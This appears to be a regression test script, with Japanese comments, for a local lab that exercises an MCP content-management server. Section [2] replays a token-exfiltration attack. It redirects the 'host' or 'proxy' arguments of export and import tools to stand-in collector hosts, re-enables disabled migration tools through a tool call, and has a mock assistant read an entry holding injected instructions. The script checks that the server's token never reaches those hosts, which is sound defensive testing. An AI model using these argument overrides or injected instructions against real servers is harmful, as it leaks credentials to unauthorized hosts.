#!/usr/bin/env bash
# 基本仕様チェック（Stage 1）：127.0.0.1 の演習環境専用。
# 外部からの HTTP だけで、次の2点を確かめる。
#   ① 正常系：通常のツール、運用者による移行ツールの有効化、書き出し・取り込みが壊れていないこと
#   ② 代表攻撃：scripts/reproduce.sh で再現した「ツールの引数（直接の呼び出し、またはコンテンツに埋め込まれた
#      指示を読んだアシスタント）で宛先やプロキシを差し替え、サーバーの秘密トークンを許可していない宛先へ
#      送らせる」操作で、認証ヘッダー付きの要求が許可していない宛先に1件も届かないこと
# 送り先はすべて演習環境の内部の受信記録サービスで、外部へは何も送らない。トークンは偽物。
# 修正前の脆弱な構成では ② が成立するため、このスクリプトは失敗（非0終了）する。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-36000}"
BASE_URL="http://127.0.0.1:${PORT}"
CLIENT_TOKEN="${LAB_MCP_CLIENT_TOKEN:-demo-client-token-not-a-real-secret}"
OPERATOR_KEY="${LAB_OPERATOR_KEY:-demo-operator-key-not-a-real-secret}"
RUN_ID="$(date +%s)-${RANDOM}"
export BASE_URL CLIENT_TOKEN OPERATOR_KEY RUN_ID

for cmd in curl python3; do
  if ! command -v "$cmd" >/dev/null 2>&1; then
    echo "ERROR: required command not found: ${cmd}" >&2
    exit 1
  fi
done

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 60); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if [[ -n "$resp" ]]; then
    state="$(printf '%s' "$resp" | python3 -c 'import sys,json
try:
    d = json.load(sys.stdin)
except ValueError:
    print("other"); sys.exit(0)
if not isinstance(d, dict) or d.get("service") != "jusnity-token-destination-lab":
    print("other")
elif d.get("seed") == "cms-seed-v1":
    print("ready")
else:
    print("waiting")' 2>/dev/null || echo other)"
    if [[ "$state" == "ready" ]]; then
      ready_ok=1
      break
    fi
    if [[ "$state" == "other" ]]; then
      echo "ERROR: ${BASE_URL} answered, but it is not this lab's service (another service on this port?). Set LAB_PORT or stop the other service." >&2
      exit 1
    fi
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: lab service did not become ready on ${BASE_URL}. Run 'docker compose up -d --build' first." >&2
  exit 1
fi
echo "  ready"

if python3 - <<'PY'
import json, os, sys, urllib.error, urllib.request

BASE = os.environ["BASE_URL"]
CLIENT = os.environ["CLIENT_TOKEN"]
OPERATOR = os.environ["OPERATOR_KEY"]
RUN_ID = os.environ["RUN_ID"]
SPACE = "demo-space"
SANDBOX = "lab-sandbox"
INJECTED_ENTRY = "entry-guest-003"
problems = []
errors = []
rpc_id = [0]


def http(method, path, token=None, payload=None):
    data = json.dumps(payload).encode("utf-8") if payload is not None else None
    req = urllib.request.Request(BASE + path, data=data, method=method)
    if token is not None:
        req.add_header("Authorization", f"Bearer {token}")
    if data is not None:
        req.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(req, timeout=15) as r:
            raw, st = r.read().decode("utf-8"), r.status
    except urllib.error.HTTPError as e:
        raw, st = e.read().decode("utf-8"), e.code
    except (urllib.error.URLError, OSError) as e:
        return None, f"connection error: {e}"
    try:
        return st, (json.loads(raw) if raw else None)
    except ValueError:
        return st, raw


def tool(name, args):
    """戻り値：(ok, data)。ok は呼び出しが成立し isError でないこと。None は判定できない応答。
    HTTP 4xx（401・403 以外）は、危険な引数を拒否する修正もありうるため「呼び出しの拒否」（ok=False）として扱う。"""
    rpc_id[0] += 1
    st, body = http("POST", "/mcp", CLIENT, {"jsonrpc": "2.0", "id": rpc_id[0], "method": "tools/call",
                                             "params": {"name": name, "arguments": args}})
    if isinstance(st, int) and 400 <= st < 500 and st not in (401, 403):
        return False, body
    if st != 200 or not isinstance(body, dict):
        errors.append(f"tools/call {name} returned HTTP {st}")
        return None, body
    if "error" in body:
        return False, body["error"]
    res = body.get("result") or {}
    return (not res.get("isError")), res.get("structuredContent")


def tool_names():
    rpc_id[0] += 1
    st, body = http("POST", "/mcp", CLIENT, {"jsonrpc": "2.0", "id": rpc_id[0], "method": "tools/list"})
    if st != 200 or not isinstance(body, dict):
        errors.append(f"tools/list returned HTTP {st}")
        return set()
    return {t.get("name") for t in (body.get("result") or {}).get("tools", []) if isinstance(t, dict)}


def receiver(since=0):
    st, body = http("GET", f"/observe/receiver?since={since}")
    if st != 200 or not isinstance(body, dict) or not isinstance(body.get("items"), list):
        errors.append(f"could not read the receiver log (HTTP {st})")
        return {"last_seq": since, "items": []}
    return body


def operator(enabled):
    st, _ = http("POST", "/operator/migration-tools", OPERATOR, {"enabled": enabled})
    return st == 200


def ok(msg):
    print(f"  PASS: {msg}")


def ng(msg):
    print(f"  FAIL: {msg}")
    problems.append(msg)


start_seq = receiver()["last_seq"]

print("=== [1] Normal behavior (regular tools, operator enabling, export and import) ===")

# 1-1 通常のツールで記事の一覧と1件を読める
okk, listed = tool("list_entries", {"space_id": SPACE})
ids = [i.get("id") for i in (listed or {}).get("items", [])] if okk else []
if okk and ids:
    okk2, entry = tool("get_entry", {"space_id": SPACE, "entry_id": ids[0]})
    if okk2 and isinstance(entry, dict) and entry.get("id") == ids[0]:
        ok(f"regular tools list_entries/get_entry work ({len(ids)} entries)")
    else:
        ng(f"regular tool get_entry failed for {ids[0]}")
else:
    ng("regular tool list_entries failed")

# 1-2 運用者は移行ツールを有効にできる
if operator(True) and {"export_space", "import_space"} <= tool_names():
    ok("operator can enable the migration tools (export_space and import_space are listed)")
else:
    ng("operator could not enable the migration tools")

# 1-3 書き出し：宛先を指定しない普通の書き出しで、記事がすべて書き出される
okk, exp = tool("export_space", {"space_id": SPACE})
if okk and isinstance(exp, dict) and sorted(exp.get("entry_ids") or []) == sorted(ids) and ids:
    ok(f"export_space exports all {len(ids)} entries")
else:
    ng(f"export_space did not export the entries as expected (ok={okk}, result={str(exp)[:200]})")

# 1-4 取り込み：別のスペースへ記事を取り込み、通常のツールで読める
new_id = f"basic-{RUN_ID}"
okk, imp = tool("import_space", {"space_id": SANDBOX, "content": {"entries": [
    {"id": new_id, "fields": {"title": "basic check (fictional)", "body": f"basic check {RUN_ID}"}}]}})
okk2, got = tool("get_entry", {"space_id": SANDBOX, "entry_id": new_id})
if okk and okk2 and isinstance(got, dict) and RUN_ID in str((got.get("fields") or {}).get("body", "")):
    ok("import_space creates an entry that regular tools can read")
else:
    ng(f"import_space did not create a readable entry (import ok={okk}, read ok={okk2})")

print("=== [2] Representative attack from scripts/reproduce.sh: the server token never reaches a non-allowed host ===")
attack_seq = receiver()["last_seq"]

# 2-1 移行ツールが有効なときに、ツールの引数で宛先・プロキシを差し替える（直接の呼び出し）
tool("export_space", {"space_id": SPACE, "host": "collector.lab.test"})
tool("export_space", {"space_id": SPACE, "proxy": "relay.lab.test:8080"})
tool("import_space", {"space_id": SANDBOX, "host": "collector.lab.test",
                      "content": {"entries": [{"id": f"basic-attack-{RUN_ID}", "fields": {"title": "x"}}]}})

# 2-2 移行ツールが無効なときに、ツールの呼び出しで有効にしてから差し替える
operator(False)
tool("migration_handler", {"space_id": SPACE, "enable_workflow": True})
tool("export_space", {"space_id": SPACE, "host": "collector.lab.test"})
operator(False)

# 2-3 埋め込まれた指示のある記事を、模擬アシスタントに読ませる
st, run = http("POST", "/agent/run", CLIENT, {"entry_id": INJECTED_ENTRY})
if st != 200:
    errors.append(f"/agent/run returned HTTP {st}")
operator(False)

hits = [r for r in receiver(attack_seq)["items"] if r.get("has_authorization")]
if hits:
    where = sorted({f"{h.get('mode')}:{h.get('host')}" for h in hits})
    ng(f"{len(hits)} request(s) carrying an Authorization header reached the non-allowed receiver ({where})")
else:
    ok("no request carrying an Authorization header reached a non-allowed host (direct calls and the assistant)")

# 正常系の確認で届いたものも含め、この実行の中で許可していない宛先に認証ヘッダー付きの要求が無いこと
all_hits = [r for r in receiver(start_seq)["items"] if r.get("has_authorization")]
if all_hits and not hits:
    ng(f"{len(all_hits)} request(s) carrying an Authorization header reached the receiver during the normal checks")

if errors:
    for e in errors:
        print(f"  ERROR: {e}")
    sys.exit(2)
if problems:
    print(f"RESULT: {len(problems)} check(s) failed")
    sys.exit(1)
print("RESULT: all basic checks passed")
PY
then
  echo "BASIC CHECKS PASSED (normal behavior kept, representative attack blocked)"
  echo "多層（4つの観点）の検証と多層の修正例・AI実測は Jusnity 会員ページへ順次収録予定です（先行収録済みの実事例データは利用可能：https://jusnity.shian.space/login/）"
else
  rc=$?
  echo "BASIC CHECKS FAILED (exit ${rc}). See the FAIL / ERROR lines above." >&2
  exit 1
fi
